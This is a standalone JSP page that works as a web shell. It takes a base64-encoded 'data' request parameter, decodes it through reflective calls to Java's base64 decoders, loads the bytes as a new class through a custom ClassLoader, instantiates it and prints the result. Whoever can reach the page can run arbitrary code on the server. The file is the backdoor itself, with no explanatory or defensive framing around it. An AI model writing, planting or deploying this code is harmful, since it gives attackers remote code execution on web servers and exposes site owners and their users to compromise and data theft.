<%@ page trimDirectiveWhitespaces="true" contentType="text/plain; charset=UTF-8" %><%!
static byte[] decodeBase64(String base64Str) throws Exception {
    try {
        Class<?> decoderClass = Class.forName("sun.misc.BASE64Decoder");
        return (byte[]) decoderClass.getMethod("decodeBuffer", String.class).invoke(decoderClass.newInstance(), base64Str);
    } catch (Exception fallback) {
        Class<?> decoderClass = Class.forName("java.util.Base64");
        Object decoder = decoderClass.getMethod("getDecoder").invoke(null);
        return (byte[]) decoder.getClass().getMethod("decode", String.class).invoke(decoder, base64Str);
    }
}
%><%
String data = request.getParameter("data");
if (data == null) {
    response.sendError(HttpServletResponse.SC_BAD_REQUEST, "missing data");
    return;
}
try {
    byte[] bytes = decodeBase64(data);
    ClassLoader parent = Thread.currentThread().getContextClassLoader();
    Class<?> definedClass = new ClassLoader(parent) {
        Class<?> define(byte[] bytecode) {
            return defineClass(null, bytecode, 0, bytecode.length);
        }
    }.define(bytes);
    Object obj = definedClass.newInstance();
    out.print(obj);
} catch (Exception e) {
    throw new RuntimeException(e);
}
%>
